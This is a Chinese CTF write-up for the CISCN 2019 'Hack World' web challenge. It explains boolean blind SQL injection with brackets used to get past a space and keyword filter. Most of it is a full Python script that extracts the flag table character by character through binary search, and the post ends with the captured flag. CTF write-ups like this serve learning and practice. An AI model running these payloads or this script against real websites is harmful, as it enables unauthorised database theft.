---
title: "[CISCN 2019 华北 Day2] Web1：SQL 布尔盲注脚本自动提取 flag"
date: 2026-12-10 16:30:00 +0800
categories: [CTF竞赛]
tags: [SQL注入, 布尔盲注, WAF绕过, 脚本, CISCN]
---

题目直接告诉你表名和列名都是 flag，id 拼进 SQL 但不回显查询，只有两句固定回显（id=1 真 / id=2 假）。WAF 过滤了空格、or、and、union、#、--、减号，于是用括号顶掉空格，构造 id=if(ascii(substr((select(flag)from(flag)),1,1))>77,1,2) 靠真假回显逐位判断。附 Python 布尔盲注脚本，一条命令自动跑出 flag：NSSCTF{3e15edfc-bad2-42b0-9c95-a37ddca3c86c}。
![image-20261210160737-81871du](https://toxic1-sudo.github.io/assets/posts/ciscn2019-web1-blind-sqli/image-20261210160737-81871du.png)
```
All You Want Is In Table 'flag' and the column is 'flag'
Now, just give the id of passage
```
题目告诉我们表名和列名都是flag
Table 'flag' and the column is 'flag'
## 正常逻辑
写入数字 1 2
```
# POST
id=1

Hello, glzjin wants a girlfriend.

# POST
id=2

Do you want to be my girlfriend?

```
注意这里相当于给了 1 和 0 的两种回显
## waf
‘or 1=1 —+ 会有SQL Injection Checked.出现,
也就是存在WAF
找到一些waf
```
--+
=
or
#
%23 (空格)
```
猜测语句为
```
SELECT * FROM users WHERE id = ?
```
那么可以利用回显来做if判断
```
id=if(ascii(substr((select(flag)from(flag)),1,1))=97,1,2)
```
也就是判断 `ascii(substr((select(flag)from(flag)),1,1))=97` 是否正确
如果正确就输入1 不对输入2, 不同输入会让系统输出不同的text
## Payload
```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Hack World 布尔盲注自动提取脚本
用法:
    python hackworld_blind.py                       # 用默认靶机地址
    python hackworld_blind.py http://x.x.x.x:port/index.php

原理:
    题目把 id 直接拼进 SQL, 不回显查询结果, 只有两句固定回显:
        命中 id=1  -> "Hello, glzjin wants a girlfriend."   => 条件为真
        命中 id=2  -> "Do you want to be my girlfriend?"    => 条件为假
    过滤: 空格 / or / and / union / # / -- / 减号  (select、substr、ascii、hex 可用)
    所以全部用括号顶掉空格, payload 形如:
        if(ascii(substr((select(flag)from(flag)),1,1))>77,1,2)
"""
import sys
import time
import urllib.parse
import urllib.request

TARGET = sys.argv[1] if len(sys.argv) > 1 else \
    "http://node4.anna.nssnode.cn:27438/index.php"

TABLE = "flag"
COLUMN = "flag"
MAX_LEN = 120          # 最多猜这么多位, 越界会自己停
RETRY = 3
TIMEOUT = 15

def send(payload):
    """POST 一次, 返回页面全文"""
    data = urllib.parse.urlencode({"id": payload}).encode()
    req = urllib.request.Request(
        TARGET, data=data, headers={"User-Agent": "Mozilla/5.0"})
    last_err = None
    for _ in range(RETRY):
        try:
            return urllib.request.urlopen(req, timeout=TIMEOUT).read().decode(
                "utf-8", "replace")
        except Exception as e:          # 网络抖动重试
            last_err = e
            time.sleep(0.6)
    raise RuntimeError("请求失败: %s | payload=%s" % (last_err, payload))

def ask(cond):
    """把条件塞进 if(), 依据回显判断真假"""
    body = send("if(%s,1,2)" % cond)
    if "SQL Injection" in body:
        raise RuntimeError("命中黑名单: %s" % cond)
    if "Hello, glzjin" in body:
        return True
    if "Do you want to be my girlfriend" in body:
        return False
    raise RuntimeError("回显无法识别, 片段=%r, payload=%s"
                       % (body[-200:].strip(), cond))

def ascii_at(pos):
    """取第 pos 个字符的 ascii 码, 越界返回 0"""
    return "ascii(substr((select(%s)from(%s)),%d,1))" % (COLUMN, TABLE, pos)

def char_at(pos):
    """二分 char, 返回字符; 位置越界返回 None"""
    if not ask(ascii_at(pos) + ">0"):
        return None
    lo, hi = 0, 128
    while lo + 1 < hi:
        mid = (lo + hi) // 2
        if ask(ascii_at(pos) + ">%d" % mid):
            lo = mid
        else:
            hi = mid
    return chr(hi)

def length_of_flag():
    """二分取长度"""
    base = "(select(%s)from(%s))" % (COLUMN, TABLE)
    lo, hi = 0, 200
    while lo + 1 < hi:
        mid = (lo + hi) // 2
        if ask("length(%s)>%d" % (base, mid)):
            lo = mid
        else:
            hi = mid
    return hi

def verify(flag):
    """用 hex() 分段比对复核, 全程不出现花括号和减号, 绕开黑名单"""
    hexstr = flag.encode().hex().upper()
    base = "(select(%s)from(%s))" % (COLUMN, TABLE)
    ok = True
    for i in range(0, len(hexstr), 40):
        seg = hexstr[i:i + 40]
        pos = i // 2 + 1
        ln = len(seg) // 2
        cond = "hex(substr(%s,%d,%d))='%s'" % (base, pos, ln, seg)
        good = ask(cond)
        ok = ok and good
        print("    第 %2d 位起 %2d 字节  %s  %s"
              % (pos, ln, seg, "一致" if good else "不一致"))
    return ok

def main():
    print("目标: %s" % TARGET)
    print("-" * 60)
    print("[1] 探测回显(确认 oracle 方向)")
    if not ask(ascii_at(1) + ">0"):
        print("    第 1 位都取不到, 检查地址或过滤规则")
        return
    first = char_at(1)
    print("    第 1 位 = %r" % first)

    print("[2] 取长度")
    n = length_of_flag()
    print("    length = %d" % n)

    print("[3] 逐位二分提取")
    flag = ""
    for pos in range(1, min(n, MAX_LEN) + 1):
        c = char_at(pos)
        if c is None:
            print("    第 %d 位为空, 提前结束" % pos)
            break
        flag += c
        print("    [%3d] %-3r  %s" % (pos, c, flag))

    print("-" * 60)
    print("FLAG = %s" % flag)

    print("[4] hex 分段复核")
    if verify(flag):
        print("复核全部一致, flag 确认无误")
    else:
        print("复核有不一致处, 建议重跑或人工检查")

if __name__ == "__main__":
    main()
```
NSSCTF{3e15edfc-bad2-42b0-9c95-a37ddca3c86c}
